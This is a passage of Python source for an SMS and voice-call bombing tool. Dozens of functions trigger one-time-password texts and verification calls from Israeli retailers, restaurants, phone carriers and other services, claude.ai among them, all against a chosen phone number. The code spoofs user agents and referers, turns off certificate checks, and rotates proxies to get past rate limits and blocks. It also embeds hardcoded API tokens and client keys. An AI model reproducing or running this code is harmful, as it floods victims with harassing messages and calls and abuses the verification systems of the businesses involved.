    payload = {'Cellphone': f'972{phone_number[1:]}', 'Destination': True, 'OTPFlag': 'B2C', 'OTPFor': '', 'Platform_type': '', 'RequestID': request_id, 'Transfer_Type': '', 'UserId': '', 'User_type': '', 'documentModule': True, 'isUpdateToTargetSystem': 'B2CFG', 'targetSystem': 'UD User', 'userGrpFromJson': 'b2c', 'userIDFromJson': 'b2c'}
    headers = {'User-Agent': generate_user_agent(), 'Accept': '*/*', 'Content-Type': 'application/json', 'Origin': 'https://b2c.we-sure.co.il', 'Referer': 'https://b2c.we-sure.co.il/'}
    scraper = cloudscraper.create_scraper() if proxies else _WESURE_SCRAPER
    try:
        return scraper.post(url, json=payload, headers=headers, timeout=1, proxies=proxies)
    except Exception:
        return None

def send_sms_wesure(phone_number, proxies):
    return _send_wesure(phone_number, 'SMS', proxies)

def send_call_wesure(phone_number, proxies):
    return _send_wesure(phone_number, 'Voice', proxies)

def send_sms_burgeranch(phone_number, proxies):
    return fire_request('POST', 'https://app.burgeranch.co.il/_a/aff_otp_auth', data={'phone': phone_number}, referer='https://app.burgeranch.co.il/', proxies=proxies)

def send_sms_bfresh(phone_number, proxies):
    return fire_request('POST', 'https://b-fresh.org.il/_a/aff_otp_auth', data={'phone': phone_number}, referer='https://b-fresh.org.il/', proxies=proxies)

def send_sms_pizzahut(phone_number, proxies):
    boundary = f'----WebKitFormBoundary{uuid.uuid4().hex}'
    headers = {'User-Agent': generate_user_agent(), 'Accept': 'application/json, text/plain, */*', 'Accept-Language': 'he-IL,he;q=0.9,en;q=0.8', 'Content-Type': f'multipart/form-data; boundary={boundary}', 'Origin': 'https://order.pizzahut.co.il', 'Referer': 'https://order.pizzahut.co.il/'}
    data = f'--{boundary}\r\nContent-Disposition: form-data; name=\"restaurant_id\"\r\n\r\n1\r\n--{boundary}\r\nContent-Disposition: form-data; name=\"phone\"\r\n\r\n{phone_number}\r\n--{boundary}\r\nContent-Disposition: form-data; name=\"testing\"\r\n\r\nfalse\r\n--{boundary}--\r\n'
    return requests.post('https://api-ns.atmos.co.il/rest/1/auth/sendValidationCode', headers=headers, data=data.encode('utf-8'), timeout=1, verify=False, proxies=proxies)

def send_sms_japanjapan(phone_number, proxies):
    boundary = f'----WebKitFormBoundary{uuid.uuid4().hex}'
    headers = {'User-Agent': generate_user_agent(), 'Accept': 'application/json, text/plain, */*', 'Accept-Language': 'he-IL,he;q=0.9,en;q=0.8', 'Content-Type': f'multipart/form-data; boundary={boundary}', 'Origin': 'https://order.atmos.rest', 'Referer': 'https://order.atmos.rest/'}
    data = f'--{boundary}\r\nContent-Disposition: form-data; name=\"restaurant_id\"\r\n\r\n2\r\n--{boundary}\r\nContent-Disposition: form-data; name=\"phone\"\r\n\r\n{phone_number}\r\n--{boundary}\r\nContent-Disposition: form-data; name=\"testing\"\r\n\r\nfalse\r\n--{boundary}--\r\n'
    return requests.post('https://api-ns.atmos.co.il/tenant/il-atmos/auth/sendValidationCode', headers=headers, data=data.encode('utf-8'), timeout=1, verify=False, proxies=proxies)

def send_sms_bethaful(phone_number, proxies):
    boundary = f'----WebKitFormBoundary{uuid.uuid4().hex}'
    headers = {'User-Agent': generate_user_agent(), 'Accept': 'application/json, text/plain, */*', 'Accept-Language': 'he-IL,he;q=0.9,en;q=0.8', 'Content-Type': f'multipart/form-data; boundary={boundary}', 'Origin': 'https://order.atmos.rest', 'Referer': 'https://order.atmos.rest/'}
    data = f'--{boundary}\r\nContent-Disposition: form-data; name=\"restaurant_id\"\r\n\r\n36\r\n--{boundary}\r\nContent-Disposition: form-data; name=\"phone\"\r\n\r\n{phone_number}\r\n--{boundary}\r\nContent-Disposition: form-data; name=\"testing\"\r\n\r\nfalse\r\n--{boundary}--\r\n'
    return requests.post('https://api-ns.atmos.co.il/tenant/il-atmos/auth/sendValidationCode', headers=headers, data=data.encode('utf-8'), timeout=1, verify=False, proxies=proxies)

def send_sms_furmans(phone_number, proxies):
    boundary = f'----WebKitFormBoundary{uuid.uuid4().hex}'
    headers = {'User-Agent': generate_user_agent(), 'Accept': 'application/json, text/plain, */*', 'Accept-Language': 'he-IL,he;q=0.9,en;q=0.8', 'Content-Type': f'multipart/form-data; boundary={boundary}', 'Origin': 'https://order.atmos.rest', 'Referer': 'https://order.atmos.rest/'}
    data = f'--{boundary}\r\nContent-Disposition: form-data; name=\"restaurant_id\"\r\n\r\n13\r\n--{boundary}\r\nContent-Disposition: form-data; name=\"phone\"\r\n\r\n{phone_number}\r\n--{boundary}\r\nContent-Disposition: form-data; name=\"testing\"\r\n\r\nfalse\r\n--{boundary}--\r\n'
    return requests.post('https://api-ns.atmos.co.il/tenant/il-atmos/auth/sendValidationCode', headers=headers, data=data.encode('utf-8'), timeout=1, verify=False, proxies=proxies)

def send_sms_burgerking(phone_number, proxies):
    return fire_request('POST', 'https://www.burgerking.co.il/_a/aff_otp_auth', data={'phone': phone_number}, referer='https://www.burgerking.co.il/', proxies=proxies)

def send_sms_alonzo(phone_number, proxies):
    boundary = f'----WebKitFormBoundary{uuid.uuid4().hex}'
    headers = {'User-Agent': generate_user_agent(), 'Accept': 'application/json, text/plain, */*', 'Accept-Language': 'he-IL,he;q=0.9,en;q=0.8', 'Content-Type': f'multipart/form-data; boundary={boundary}', 'Origin': 'https://order.atmos.rest', 'Referer': 'https://order.atmos.rest/'}
    data = f'--{boundary}\r\nContent-Disposition: form-data; name=\"restaurant_id\"\r\n\r\n2059\r\n--{boundary}\r\nContent-Disposition: form-data; name=\"phone\"\r\n\r\n{phone_number}\r\n--{boundary}\r\nContent-Disposition: form-data; name=\"testing\"\r\n\r\nfalse\r\n--{boundary}--\r\n'
    return requests.post('https://api-ns.atmos.co.il/rest/2059/auth/sendValidationCode', headers=headers, data=data.encode('utf-8'), timeout=1, verify=False, proxies=proxies)

def send_sms_fix(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.fixfixfixfix.co.il', proxies)

def send_sms_jackkuba(phone_number, proxies):
    return fire_request('POST', 'https://jack-kuba.co.il/customer/sms/check/', data={'telephone': phone_number}, referer='https://jack-kuba.co.il/', proxies=proxies)

def send_sms_pizzax(phone_number, proxies):
    account_guid = '11699E4E-ACED-4B7B-94DB-743DA2D231AA'
    join_channel = '74FE1A48-0FA0-4C8F-B962-6AE88A242023'
    referer = f'https://customer-profile.tabit.cloud/{account_guid}/auth/login'
    headers = {'User-Agent': generate_user_agent(), 'Accept': 'application/json, text/plain, */*', 'Content-Type': 'application/json', 'Origin': 'https://customer-profile.tabit.cloud', 'Referer': referer, 'accountGuid': account_guid, 'joinChannelGuid': join_channel, 'env': 'il', 'cpVersion': '3.7.0'}
    payload = {'mobile': phone_number}
    return requests.post('https://tabitloyaltyapi-prod.azurewebsites.net/api/customerProfile/auth/mobile', headers=headers, json=payload, timeout=1, verify=False, proxies=proxies)

def _execute_with_proxy_fallback(func, phone_number, use_webshare, proxies_list, use_proxies):
    """Try func with multiple WebShare proxies, then file proxies, then no proxy."""
    proxy_chain = []
    if use_webshare:
        for _ in range(3):
            proxy_chain.append(_get_webshare_proxies())
    if use_proxies and proxies_list:
        for _ in range(10):
            proxy_chain.append(parse_proxy(get_random_proxy(proxies_list)))
    proxy_chain.append(None)

    last_status = None
    for proxies in proxy_chain:
        try:
            response = func(phone_number, proxies)
            if response is None:
                if proxies and proxies not in (None,):
                    _mark_webshare_dead(proxies)
                continue
            status_code = response.status_code
            if 200 <= status_code < 300:
                return {'status': 'success', 'source': ''}
            if status_code in (429, 403, 407, 401):
                last_status = status_code
                if status_code in (407, 401):
                    _mark_webshare_dead(proxies)
                continue
            return {'status': 'failed', 'source': '', 'code': status_code}
        except Exception:
            if proxies:
                _mark_webshare_dead(proxies)
            continue
    if last_status:
        return {'status': 'failed', 'source': '', 'code': last_status}
    return {'status': 'error', 'source': ''}


_FUNC_CACHE = {}

def _get_func_meta(func):
    key = func.__name__
    if key not in _FUNC_CACHE:
        _FUNC_CACHE[key] = {
            'use_webshare': key.startswith('send_call_') or 'zygo' in key.lower() or 'selector' in key.lower() or 'wecar' in key.lower(),
            'source': key.replace('send_sms_', '').replace('send_call_', '').replace('_', ' ').upper()
        }
    return _FUNC_CACHE[key]

def send_task(func, phone_number, proxies_list, use_proxies):
    meta = _get_func_meta(func)
    use_webshare = meta['use_webshare']
    source = meta['source']
    result = _execute_with_proxy_fallback(func, phone_number, use_webshare, proxies_list, use_proxies)
    result['source'] = source
    return result

def send_sms_onot(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.onot.co.il', proxies)

def send_sms_golf(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.golf-il.co.il', proxies)

def send_sms_bath_and_body_works(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.bathandbodyworks.co.il', proxies)

def send_sms_panta_rei(phone_number, proxies):
    return _magento_ajax_post(phone_number, 'https://www.panta-rei.com', proxies)

def send_sms_textme(phone_number, proxies):
    payload = {'phone': phone_number, 'method': 'voice', 'source': 'system'}
    return fire_request('POST', 'https://textme.co.il/api/otp', json_data=payload, referer='https://textme.co.il/', proxies=proxies)

def send_sms_pulseem(phone_number, proxies):
    payload = {'phone': phone_number, 'type': 'voice_call'}
    return fire_request('POST', 'https://site.pulseem.co.il/services/otp/api', json_data=payload, referer='https://site.pulseem.co.il/', proxies=proxies)

def send_sms_019_sms(phone_number, proxies):
    payload = {'phone': phone_number, 'voice': 'true'}
    return fire_request('POST', 'https://www.019sms.co.il/api', json_data=payload, referer='https://www.019sms.co.il/', proxies=proxies)

def send_sms_sms4free(phone_number, proxies):
    payload = {'phone': phone_number, 'voice': 1}
    return fire_request('POST', 'https://www.sms4free.co.il/api/test-voice.php', json_data=payload, referer='https://www.sms4free.co.il/', proxies=proxies)

def send_sms_jemix(phone_number, proxies):
    data = {'action': 'send_otp', 'method': 'voice', 'phone': phone_number}
    return fire_request('POST', 'https://www.jemix.co.il/wp-admin/admin-ajax.php', data=data, referer='https://www.jemix.co.il/', proxies=proxies)

def send_sms_call2all(phone_number, proxies):
    data = {'system_id': 'ym', 'auth_type': 'voice', 'auth_value': phone_number}
    return fire_request('POST', 'https://www.call2all.co.il/ym/res/reset.php', data=data, referer='https://www.call2all.co.il/', proxies=proxies)

def send_sms_call2all_ws(phone_number, proxies):
    data = {'ws': 'LockOriginateValidationCall', 'lockToken': 'JIi7hzBK7XyMDTMy', 'contactPhone': phone_number}
    return fire_request('POST', 'https://www.call2all.co.il/ym/ws.php', data=data, referer='https://www.call2all.co.il/', proxies=proxies)

def send_sms_citycar_sms(phone_number, proxies):
    _digits = re.sub('\\D', '', str(phone_number))
    if _digits.startswith('972'):
        intl_phone = f'+{_digits}'
    elif _digits.startswith('0'):
        intl_phone = f'+972{_digits[1:]}'
    else:
        intl_phone = f'+972{_digits}'
    payload = {'phoneNumber': intl_phone, 'verifyChannel': 0, 'loginOrRegister': 2}
    return fire_request('POST', 'https://proxy1.citycar.co.il/api/verify/login', json_data=payload, referer='https://proxy1.citycar.co.il/', proxies=proxies)

def send_sms_citycar_voice(phone_number, proxies):
    _digits = re.sub('\\D', '', str(phone_number))
    if _digits.startswith('972'):
        intl_phone = f'+{_digits}'
    elif _digits.startswith('0'):
        intl_phone = f'+972{_digits[1:]}'
    else:
        intl_phone = f'+972{_digits}'
    payload = {'phoneNumber': intl_phone, 'verifyChannel': 1, 'loginOrRegister': 2}
    return fire_request('POST', 'https://proxy1.citycar.co.il/api/verify/login', json_data=payload, referer='https://proxy1.citycar.co.il/', proxies=proxies)

def send_sms_atmos_sms_1(phone_number, proxies):
    data = {'restaurant_id': '1', 'phone': phone_number, 'testing': 'false'}
    return fire_request('POST', 'https://api-ns.atmos.co.il/rest/1/auth/sendValidationCode', data=data, referer='https://api-ns.atmos.co.il/', proxies=proxies)

def send_sms_atmos_voice_1(phone_number, proxies):
    data = {'restaurant_id': '1', 'phone': phone_number, 'testing': 'false'}
    return fire_request('POST', 'https://api-ns.atmos.co.il/rest/1/auth/sendValidationCall', data=data, referer='https://api-ns.atmos.co.il/', proxies=proxies)

def send_sms_atmos_sms_2(phone_number, proxies):
    data = {'restaurant_id': '2', 'phone': phone_number, 'testing': 'false'}
    return fire_request('POST', 'https://api-ns.atmos.co.il/rest/2/auth/sendValidationCode', data=data, referer='https://api-ns.atmos.co.il/', proxies=proxies)

def send_sms_atmos_voice_2(phone_number, proxies):
    data = {'restaurant_id': '2', 'phone': phone_number, 'testing': 'false'}
    return fire_request('POST', 'https://api-ns.atmos.co.il/rest/2/auth/sendValidationCall', data=data, referer='https://api-ns.atmos.co.il/', proxies=proxies)

def send_sms_atmos_sms_3(phone_number, proxies):
    data = {'restaurant_id': '3', 'phone': phone_number, 'testing': 'false'}
    return fire_request('POST', 'https://api-ns.atmos.co.il/rest/3/auth/sendValidationCode', data=data, referer='https://api-ns.atmos.co.il/', proxies=proxies)

def send_sms_atmos_voice_3(phone_number, proxies):
    data = {'restaurant_id': '3', 'phone': phone_number, 'testing': 'false'}
    return fire_request('POST', 'https://api-ns.atmos.co.il/rest/3/auth/sendValidationCall', data=data, referer='https://api-ns.atmos.co.il/', proxies=proxies)

def send_sms_atmos_sms_4(phone_number, proxies):
    data = {'restaurant_id': '4', 'phone': phone_number, 'testing': 'false'}
    return fire_request('POST', 'https://api-ns.atmos.co.il/rest/4/auth/sendValidationCode', data=data, referer='https://api-ns.atmos.co.il/', proxies=proxies)

def send_sms_atmos_voice_4(phone_number, proxies):
    data = {'restaurant_id': '4', 'phone': phone_number, 'testing': 'false'}
    return fire_request('POST', 'https://api-ns.atmos.co.il/rest/4/auth/sendValidationCall', data=data, referer='https://api-ns.atmos.co.il/', proxies=proxies)

def send_sms_netfree(phone_number, proxies):
    _digits = re.sub('\\D', '', str(phone_number))
    if _digits.startswith('972'):
        intl_phone = f'+{_digits}'
    elif _digits.startswith('0'):
        intl_phone = f'+972{_digits[1:]}'
    else:
        intl_phone = f'+972{_digits}'
    payload = {'agreeTou': True, 'phone': intl_phone}
    return fire_request('POST', 'https://netfree.link/api/user/verify-phone/get-call', json_data=payload, referer='https://netfree.link/', proxies=proxies)

def send_sms_claude_ai(phone_number, proxies):
    _digits = re.sub('\\D', '', str(phone_number))
    if _digits.startswith('972'):
        intl_phone = f'+{_digits}'
    elif _digits.startswith('0'):
        intl_phone = f'+972{_digits[1:]}'
    else:
        intl_phone = f'+972{_digits}'
    payload = {'phone_number': intl_phone}
    return fire_request('POST', 'https://claude.ai/api/auth/send_phone_code', json_data=payload, referer='https://claude.ai/', proxies=proxies)

def send_sms_oshioshi(phone_number, proxies):
    data = {'phone': phone_number}
    return fire_request('POST', 'https://delivery.oshioshi.co.il/he/auth/register-send-code', data=data, referer='https://delivery.oshioshi.co.il/', proxies=proxies)

def send_sms_freeivr_valid(phone_number, proxies):
    _digits = re.sub('\\D', '', str(phone_number))
    if _digits.startswith('972'):
        p972 = _digits
    elif _digits.startswith('0'):
        p972 = '972' + _digits[1:]
    else:
        p972 = '972' + _digits
    payload = {'action': 'Send', 'phone': p972}
    return fire_request('POST', 'https://f2.freeivr.co.il/api/v3/plugins/MitMValidPhone', json_data=payload, referer='https://f2.freeivr.co.il/', proxies=proxies)

def send_sms_freeivr_originate(phone_number, proxies):
    _digits = re.sub('\\D', '', str(phone_number))
    if _digits.startswith('972'):
        p972 = _digits
    elif _digits.startswith('0'):
        p972 = '972' + _digits[1:]
    else:
        p972 = '972' + _digits
    payload = {'destination': p972}
    return fire_request('POST', 'https://f2.freeivr.co.il/api/originate', json_data=payload, referer='https://f2.freeivr.co.il/', proxies=proxies)

def send_sms_mitmachim(phone_number, proxies):
    payload = {'action': 'Send', 'phone': phone_number}
    return fire_request('POST', 'https://mitmachim.top/api/v3/plugins/MitMValidPhone', json_data=payload, referer='https://mitmachim.top/', proxies=proxies)

def send_sms_voicenter_click2call(phone_number, proxies):
    _digits = re.sub('\\D', '', str(phone_number))
    if _digits.startswith('972'):
        intl_phone = f'+{_digits}'
    elif _digits.startswith('0'):
        intl_phone = f'+972{_digits[1:]}'
    else:
        intl_phone = f'+972{_digits}'
    payload = {'code': '123456', 'phone': '0541234567', 'target': intl_phone, 'action': 'call'}
    return fire_request('POST', 'https://api.voicenter.com/ForwardDialer/click2call.aspx', json_data=payload, referer='https://api.voicenter.com/', proxies=proxies)

def send_sms_voicenter_dialer(phone_number, proxies):
    _digits = re.sub('\\D', '', str(phone_number))
    if _digits.startswith('972'):
        intl_phone = f'+{_digits}'
    elif _digits.startswith('0'):
        intl_phone = f'+972{_digits[1:]}'
    else:
        intl_phone = f'+972{_digits}'
    payload = {'Code': '123456', 'Campaign': 'CAMP001', 'Target': intl_phone}
    return fire_request('POST', 'https://api.voicenter.com/ForwardDialer/Dialer/AddCall', json_data=payload, referer='https://api.voicenter.com/', proxies=proxies)

def send_sms_inforu_voice(phone_number, proxies):
    _digits = re.sub('\\D', '', str(phone_number))
    if _digits.startswith('972'):
        p972 = _digits
    elif _digits.startswith('0'):
        p972 = '972' + _digits[1:]
    else:
        p972 = '972' + _digits
    payload = {'Phone': p972}
    return fire_request('POST', 'https://capi.inforu.co.il/api/v2/Voice/Message/Send', json_data=payload, referer='https://capi.inforu.co.il/', proxies=proxies)

def send_sms_yemot(phone_number, proxies):
    _digits = re.sub('\\D', '', str(phone_number))
    if _digits.startswith('972'):
        p972 = _digits
    elif _digits.startswith('0'):
        p972 = '972' + _digits[1:]
    else:
        p972 = '972' + _digits
    return fire_request('GET', f'https://api.yemot.tel/RunCampaign?phones={p972}', referer='https://api.yemot.tel/', proxies=proxies)

def send_sms_israel_number(phone_number, proxies):
    _digits = re.sub('\\D', '', str(phone_number))
    if _digits.startswith('972'):
        intl_phone = f'+{_digits}'
    elif _digits.startswith('0'):
        intl_phone = f'+972{_digits[1:]}'
    else:
        intl_phone = f'+972{_digits}'
    payload = {'phone': intl_phone}
    return fire_request('POST', 'https://www.israelnumber.com/api/call', json_data=payload, referer='https://www.israelnumber.com/', proxies=proxies)

def send_sms_bezeq_myapi(phone_number, proxies):
    _digits = re.sub('\\D', '', str(phone_number))
    if _digits.startswith('972'):
        p972 = _digits
    elif _digits.startswith('0'):
        p972 = '972' + _digits[1:]
    else:
        p972 = '972' + _digits
    payload = {'msisdn': p972}
    return fire_request('POST', 'https://my-api.bezeq.co.il/api/call', json_data=payload, referer='https://my-api.bezeq.co.il/', proxies=proxies)

def send_sms_pelephone(phone_number, proxies):
    payload = {'phone': phone_number, 'terms': True, 'appId': 'DIGITALMy'}
    return fire_request('POST', 'https://www.pelephone.co.il/login/api/login/otpphone/', json_data=payload, referer='https://www.pelephone.co.il/', proxies=proxies)

def send_sms_cellcom(phone_number, proxies):
    payload = {'phone': phone_number}
    return fire_request('POST', 'https://www.cellcom.co.il/api/auth/sms', json_data=payload, referer='https://www.cellcom.co.il/', proxies=proxies)

def send_sms_partner(phone_number, proxies):
    payload = {'phone': phone_number}
    return fire_request('POST', 'https://www.partner.co.il/api/register', json_data=payload, referer='https://www.partner.co.il/', proxies=proxies)

def send_sms_hot_mobile(phone_number, proxies):
    payload = {'phone': phone_number}
    return fire_request('POST', 'https://www.hotmobile.co.il/api/verify', json_data=payload, referer='https://www.hotmobile.co.il/', proxies=proxies)

def send_sms_shufersal(phone_number, proxies):
    payload = {'phone': phone_number}
    return fire_request('POST', 'https://www.shufersal.co.il/api/v1/auth/otp', json_data=payload, referer='https://www.shufersal.co.il/', proxies=proxies)

def send_sms_rami_levy(phone_number, proxies):
    payload = {'phone': phone_number}
    return fire_request('POST', 'https://www.rami-levy.co.il/api/auth/sms', json_data=payload, referer='https://www.rami-levy.co.il/', proxies=proxies)

def send_sms_mcdonalds(phone_number, proxies):
    payload = {'phone': phone_number}
    return fire_request('POST', 'https://www.mcdonalds.co.il/api/verify', json_data=payload, referer='https://www.mcdonalds.co.il/', proxies=proxies)

def send_sms_payngo(phone_number, proxies):
    payload = {'telephone': phone_number}
    return fire_request('POST', 'https://www.payngo.co.il/login/init/phone/', json_data=payload, referer='https://www.payngo.co.il/', proxies=proxies)

def send_sms_tami4(phone_number, proxies):
    payload = {'phoneNumber': phone_number, 'cookieToken': '1773745642871gciuvn5pcvhnext13', 'isMobile': False}
    return fire_request('POST', 'https://www.tami4.co.il/api/login/start-sms-otp', json_data=payload, referer='https://www.tami4.co.il/', proxies=proxies)

def send_sms_teva_naot(phone_number, proxies):
    payload = {'phoneNumber': phone_number}
    return fire_request('POST', 'https://www.tevanaot.co.il/apps/api/otp/request', json_data=payload, referer='https://www.tevanaot.co.il/', proxies=proxies)

def send_sms_american_laser(phone_number, proxies):
    return fire_request('GET', f'https://www.americanlaser.co.il/wp-json/calc/v1/send-sms?phone={phone_number}', referer='https://www.americanlaser.co.il/', proxies=proxies)

def send_sms_joe_delek(phone_number, proxies):
    return fire_request('GET', f'https://www.joedelek.co.il/loginpage?action=joegetcode&phone={phone_number}', referer='https://www.joedelek.co.il/', proxies=proxies)

def send_sms_spices_online(phone_number, proxies):
    data = {'action': 'validate_user_by_sms', 'phone': phone_number}
    return fire_request('POST', 'https://www.spicesonline.co.il/wp-admin/admin-ajax.php', data=data, referer='https://www.spicesonline.co.il/', proxies=proxies)

def send_sms_fox_home(phone_number, proxies):
    payload = {'phoneNumber': phone_number, 'uuid': 'da5161d0-3fa0-44b0-b06a-82d599cdb60a'}
    return fire_request('POST', 'https://www.foxhome.co.il/apps/dream-card/api/proxy/otp/send', json_data=payload, referer='https://www.foxhome.co.il/', proxies=proxies)

def send_sms_blendo(phone_number, proxies):
    data = {'action': 'simply-check-member-cellphone', 'cellphone': phone_number, 'captcha_response': ''}
    return fire_request('POST', 'https://blendo.co.il/wp-admin/admin-ajax.php', data=data, referer='https://blendo.co.il/', proxies=proxies)

def send_sms_jungle_club(phone_number, proxies):
    data = {'action': 'simply-check-member-cellphone', 'cellphone': phone_number, 'captcha_response': ''}
    return fire_request('POST', 'https://www.jungle-club.co.il/wp-admin/admin-ajax.php', data=data, referer='https://www.jungle-club.co.il/', proxies=proxies)

def send_sms_magic_etl(phone_number, proxies):
    payload = {'phone': phone_number}
    return fire_request('POST', 'https://story.magicetl.com/public/shopify/apps/otp-login/step-one', json_data=payload, referer='https://story.magicetl.com/', proxies=proxies)

def send_sms_care_glasses(phone_number, proxies):
    data = {'action': 'elementor_pro_forms_send_form', 'post_id': '351178', 'form_id': '7079d8dd', 'form_fields[name]': 'CyberIL', 'form_fields[phone]': phone_number, 'form_fields[email]': 'spam@cyberil.com', 'form_fields[accept]': 'on', 'form_fields[age]': '25', 'form_fields[question_1]': 'גם משקפי קריאה וגם ראייה', 'form_fields[question_2]': 'לא בטוח', 'form_fields[kupa]': 'כללית', 'form_fields[kartis]': 'כללית פלטינום'}
    return fire_request('POST', 'https://we.care.co.il/wp-admin/admin-ajax.php', data=data, referer='https://we.care.co.il/', proxies=proxies)

def send_sms_zygo_auth(phone_number, proxies):
    _digits = re.sub('\\D', '', str(phone_number))
    if _digits.startswith('972'):
        intl_phone = f'+{_digits}'
    elif _digits.startswith('0'):
        intl_phone = f'+972{_digits[1:]}'
    else:
        intl_phone = f'+972{_digits}'
    payload = {'phone': intl_phone, 'channel': 'sms'}
    return fire_request('POST', 'https://api.zygo.co.il/v2/auth/create-verify-token', json_data=payload, referer='https://api.zygo.co.il/', proxies=proxies)

def send_sms_femina_auth(phone_number, proxies):
    payload = {'phone': phone_number}
    return fire_request('POST', 'https://femina.co.il/apps/feminaapp/auth/send-code', json_data=payload, referer='https://femina.co.il/', proxies=proxies)

def send_sms_hopon(phone_number, proxies):
    payload = {'clientKey': '11687CA9-2165-43F5-96FA-9277A03ABA9E', 'countryCode': '972', 'phone': phone_number, 'phoneCall': False}
    return fire_request('POST', 'https://api.hopon.co.il/v0.15/1/isr/users', json_data=payload, referer='https://api.hopon.co.il/', proxies=proxies)

def send_sms_laline(phone_number, proxies):
    payload = {'phoneNumber': phone_number, 'uuid': '3214de05-19db-486e-8a94-f21da34d8bdd'}
    return fire_request('POST', 'https://www.laline.co.il/apps/dream-card/api/proxy/otp/send', json_data=payload, referer='https://www.laline.co.il/', proxies=proxies)

def send_sms_go_mobile(phone_number, proxies):
    payload = {'phone': phone_number}
    return fire_request('POST', 'https://api.gomobile.co.il/api/login', json_data=payload, referer='https://api.gomobile.co.il/', proxies=proxies)

def send_sms_trusty(phone_number, proxies):
    payload = {'email': '', 'phone': phone_number, 'process_name': 'normal_login', 'provider_api_key': 'F6BH5ED', 'provider_api_token': 'QLBLZTVcfnAf3DXqlFFvwJ2f2F3yTA33btswlNHN34Dv0bktWNdH5Q2OhKTH'}
    return fire_request('POST', 'https://trusty.co.il/api/auth/ask-for-auth-code', json_data=payload, referer='https://trusty.co.il/', proxies=proxies)

def send_sms_super_pharm(phone_number, proxies):
    payload = {'phone': phone_number}
    return fire_request('POST', 'https://www.super-pharm.co.il/api/sms', json_data=payload, referer='https://www.super-pharm.co.il/', proxies=proxies)

def send_sms_ivory(phone_number, proxies):
    return fire_request('GET', f'https://www.ivory.co.il/user/login/sendCodeSms/temp@gmail.com/{phone_number}', referer='https://www.ivory.co.il/', proxies=proxies)

def send_sms_house_men(phone_number, proxies):
    data = {'action': 'simply-check-member-cellphone', 'cellphone': phone_number}
    return fire_request('POST', 'https://housemen.co.il/wp-admin/admin-ajax.php', data=data, referer='https://housemen.co.il/', proxies=proxies)

def send_sms_zipnet_otp(phone_number, proxies):
    data = {'action': 'send_otp', 'mobile_number': phone_number, 'nonce': 'c544a48969'}
    return fire_request('POST', 'https://zipnet.co.il/wp-admin/admin-ajax.php', data=data, referer='https://zipnet.co.il/', proxies=proxies)

def send_sms_dutyfree_graphql(phone_number, proxies):
    payload = {'operationName': 'SendOtpCode', 'query': 'mutation SendOtpCode($value: String) {\n  sendOtpCode(input: {mobile: $value}) {\n    result\n    message\n    __typename\n  }\n}\n', 'variables': {'value': phone_number}}
    return fire_request('POST', 'https://www.dutyfree.co.il/graphql', json_data=payload, referer='https://www.dutyfree.co.il/', proxies=proxies)

def send_sms_coverai_analytics(phone_number, proxies):
    payload = {'eventName': 'reg_otp_sent_0', 'clientId': '8476095170.6724037030', 'mobile': phone_number, 'params': '{"timestamp":"2026-07-16T02:18:35.376Z"}'}
    return fire_request('POST', 'https://my.coverai.co.il/prsnl/marketing-report/google-analytics/login', json_data=payload, referer='https://my.coverai.co.il/', proxies=proxies)

def send_sms_histadrut_otp(phone_number, proxies):
    payload = {'phone': phone_number}
    return fire_request('POST', 'https://api-endpoints.histadrut.org.il/signup/send_code', json_data=payload, referer='https://api-endpoints.histadrut.org.il/', proxies=proxies)

def send_sms_dreamax_otp(phone_number, proxies):
    payload = {'phone': phone_number, 'token': '89048231091480192840124111111'}
    return fire_request('POST', 'https://api.dreamax.co.il/rest/send_otp', json_data=payload, referer='https://api.dreamax.co.il/', proxies=proxies)

def send_sms_keyz_cognito(phone_number, proxies):
    _digits = re.sub('\\D', '', str(phone_number))
    if _digits.startswith('972'):
        intl_phone = f'+{_digits}'
    elif _digits.startswith('0'):
        intl_phone = f'+972{_digits[1:]}'
    else:
        intl_phone = f'+972{_digits}'
    payload = {'phoneNumber': intl_phone}
    return fire_request('POST', 'https://keyz.ai/carlisting/api/auth/cognito/start', json_data=payload, referer='https://keyz.ai/', proxies=proxies)

def send_sms_loveme_token(phone_number, proxies):
    _digits = re.sub('\\D', '', str(phone_number))
    if _digits.startswith('972'):
        p972 = _digits
    elif _digits.startswith('0'):
        p972 = '972' + _digits[1:]
    else:
        p972 = '972' + _digits
    payload = {'cellularNumber': p972}
    return fire_request('POST', 'https://m.loveme.co.il/Registration/SendCellularToken', json_data=payload, referer='https://m.loveme.co.il/', proxies=proxies)

def send_sms_hi_mami_otp(phone_number, proxies):
    payload = {'phoneNumber': phone_number}
    return fire_request('POST', 'https://api.hi-mami.com/auth/otp/request', json_data=payload, referer='https://api.hi-mami.com/', proxies=proxies)

def send_sms_rexail_otp(phone_number, proxies):
    payload = {'cellPhone': phone_number}
    return fire_request('POST', 'https://client-il.rexail.com/client/apply-for-authentication', json_data=payload, referer='https://client-il.rexail.com/', proxies=proxies)

def send_sms_rexail_whatsapp(phone_number, proxies):
    payload = {'cellPhone': phone_number, 'selectedAuthenticationMethod': 'WHATSAPP'}
    return fire_request('POST', 'https://client-il.rexail.com/client/apply-for-authentication', json_data=payload, referer='https://client-il.rexail.com/', proxies=proxies)

def send_sms_zest_otp(phone_number, proxies):
    data = {'wc-ajax': 'validate_user_by_sms', 'phone': phone_number, 'woocommerce-login-nonce': 'bf9f78d436', '_wp_http_referer': '/', 'redirect': 'https://www.zest.co.il'}
    return fire_request('POST', 'https://www.zest.co.il/?wc-ajax=validate_user_by_sms', data=data, referer='https://www.zest.co.il/', proxies=proxies)

def send_sms_bonitademas_otp(phone_number, proxies):
    payload = {'action': 'login', 'otpBy': 'sms', 'otpValue': phone_number}
    return fire_request('POST', 'https://bonitademas.co.il/apps/imapi-customer', json_data=payload, referer='https://bonitademas.co.il/', proxies=proxies)

def send_sms_chitadelivery_send(phone_number, proxies):
    payload = {'phoneNumber': phone_number}
    return fire_request('POST', 'https://chitadelivery-cx.com/usersapi/Authentication/SendOtpPinCode', json_data=payload, referer='https://chitadelivery-cx.com/', proxies=proxies)

def send_sms_chitadelivery_resend(phone_number, proxies):
    payload = {'phoneNumber': phone_number}
    return fire_request('POST', 'https://chitadelivery-cx.com/usersapi/Authentication/ResendOtpCode', json_data=payload, referer='https://chitadelivery-cx.com/', proxies=proxies)

def send_sms_point_otp(phone_number, proxies):
    _digits = re.sub('\\D', '', str(phone_number))
    if _digits.startswith('972'):
        intl_phone = f'+{_digits}'
    elif _digits.startswith('0'):
        intl_phone = f'+972{_digits[1:]}'
